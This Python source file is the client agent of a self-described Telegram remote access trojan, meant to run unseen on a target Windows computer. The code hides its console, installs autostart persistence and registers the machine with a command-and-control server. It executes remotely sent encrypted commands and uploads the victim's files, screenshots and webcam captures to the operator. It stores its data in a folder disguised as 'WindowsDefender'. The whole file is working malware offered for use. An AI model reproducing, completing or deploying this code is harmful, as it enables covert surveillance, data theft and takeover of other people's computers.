"""Telegram RAT client agent — runs on the target computer.

Registers with the C2 server (phone), polls for encrypted commands,
executes them, and sends results back. Designed to be compiled with
PyInstaller into a single windowless executable.
"""
import os
import sys
import json
import time
import threading
import socket
import platform
from pathlib import Path

import requests

# Allow running both from source root and from a PyInstaller bundle.
if __package__ in (None, ""):
    sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from client.hide import hide_console
from client.persistence import setup_autostart
from client import commands
from core.crypto import Crypto

BASE_DIR = Path(__file__).resolve().parent.parent
CONFIG_PATH = BASE_DIR / "config.json"


def load_config():
    if CONFIG_PATH.exists():
        try:
            return json.loads(CONFIG_PATH.read_text())
        except Exception:
            return {}
    return {}


cfg = load_config()

SERVER_URL = cfg.get("server_url") or os.getenv("SERVER_URL", "http://127.0.0.1:8080").rstrip("/")
CLIENT_TOKEN = cfg.get("client_token") or os.getenv("CLIENT_TOKEN", "")
COMMAND_KEY = cfg.get("command_key") or os.getenv("COMMAND_KEY", "")
DEVICE_ID = (
    cfg.get("device_id")
    or os.getenv("DEVICE_ID")
    or f"{platform.node()}_{socket.gethostname()}"
)
POLL_INTERVAL = float(cfg.get("poll_interval") or os.getenv("POLL_INTERVAL", "5"))
HEARTBEAT_INTERVAL = float(cfg.get("heartbeat_interval") or os.getenv("HEARTBEAT_INTERVAL", "60"))

HEADERS = {"Authorization": f"Bearer {CLIENT_TOKEN}"}
crypto = Crypto(COMMAND_KEY) if COMMAND_KEY else None


def register():
    payload = {
        "device_id": DEVICE_ID,
        "hostname": platform.node(),
        "os": f"{platform.system()} {platform.release()}",
        "ip": socket.gethostbyname(socket.gethostname()),
    }
    try:
        r = requests.post(f"{SERVER_URL}/register", json=payload, headers=HEADERS, timeout=10)
        return r.status_code == 200
    except Exception:
        return False


def heartbeat():
    try:
        requests.post(
            f"{SERVER_URL}/heartbeat",
            json={"device_id": DEVICE_ID},
            headers=HEADERS,
            timeout=5,
        )
    except Exception:
        pass


def poll():
    try:
        r = requests.get(
            f"{SERVER_URL}/poll",
            params={"device_id": DEVICE_ID},
            headers=HEADERS,
            timeout=10,
        )
        if r.status_code == 204:
            return []
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return []


def upload_file(path):
    try:
        with open(path, "rb") as f:
            files = {"file": (Path(path).name, f)}
            r = requests.post(
                f"{SERVER_URL}/file",
                files=files,
                headers={"Authorization": f"Bearer {CLIENT_TOKEN}"},
                timeout=30,
            )
        return r.status_code == 200
    except Exception:
        return False


def download_file(filename):
    try:
        r = requests.get(
            f"{SERVER_URL}/download/{filename}",
            headers={"Authorization": f"Bearer {CLIENT_TOKEN}"},
            timeout=30,
        )
        if r.status_code == 200:
            target = DATA_DIR / filename
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_bytes(r.content)
            return str(target)
    except Exception:
        pass
    return None


def send_result(cmd_id, output, success, rtype="text", file_path=None):
    payload = {
        "device_id": DEVICE_ID,
        "cmd_id": cmd_id,
        "output": output,
        "success": bool(success),
        "result_type": rtype,
    }
    if file_path:
        payload["file_path"] = file_path
    try:
        requests.post(f"{SERVER_URL}/result", json=payload, headers=HEADERS, timeout=10)
    except Exception:
        pass


DATA_DIR = Path(os.getenv("APPDATA", Path.home())) / "WindowsDefender"
DATA_DIR.mkdir(parents=True, exist_ok=True)


def heartbeat_loop():
    while True:
        try:
            heartbeat()
        except Exception:
            pass
        time.sleep(HEARTBEAT_INTERVAL)


def main():
    hide_console()
    setup_autostart()

    # Register with the C2 server; retry until reachable.
    while not register():
        time.sleep(5)

    threading.Thread(target=heartbeat_loop, daemon=True).start()

    while True:
        try:
            for item in poll():
                if crypto:
                    cmd = crypto.decrypt(item["payload"])
                else:
                    cmd = item
                cmd_id = cmd.get("cmd_id")
                command = cmd.get("command")
                data = cmd.get("data", {})

                # --- server -> client file upload ---------------------------
                if command == "upload":
                    filename = data.get("filename", "")
                    saved = download_file(filename)
                    if saved:
                        output = f"Downloaded: {filename}"
                        file_path = None
                        rtype = "text"
                    else:
                        output = f"Download failed: {filename}"
                        file_path = None
                        rtype = "text"
                    send_result(cmd_id, output, True, rtype, file_path)
                    continue

                output, file_path, rtype = commands.execute(command, data)

                # For sendfile, the agent read the file locally; now upload it
                # to the server so the operator can retrieve it from data/uploads/.
                if command == "sendfile" and file_path:
                    if upload_file(file_path):
                        output = f"File uploaded to server: {Path(file_path).name}"
                        rtype = "text"
                        file_path = None
                    else:
                        output = f"{output}\n(file upload to server failed)"
                        file_path = None

                send_result(cmd_id, output, True, rtype, file_path)

                # Clean up temporary screenshots/webcam captures after sending.
                if file_path and rtype in ("photo", "document"):
                    try:
                        Path(file_path).unlink(missing_ok=True)
                    except Exception:
                        pass
        except Exception:
            pass

        time.sleep(POLL_INTERVAL)


if __name__ == "__main__":
    main()
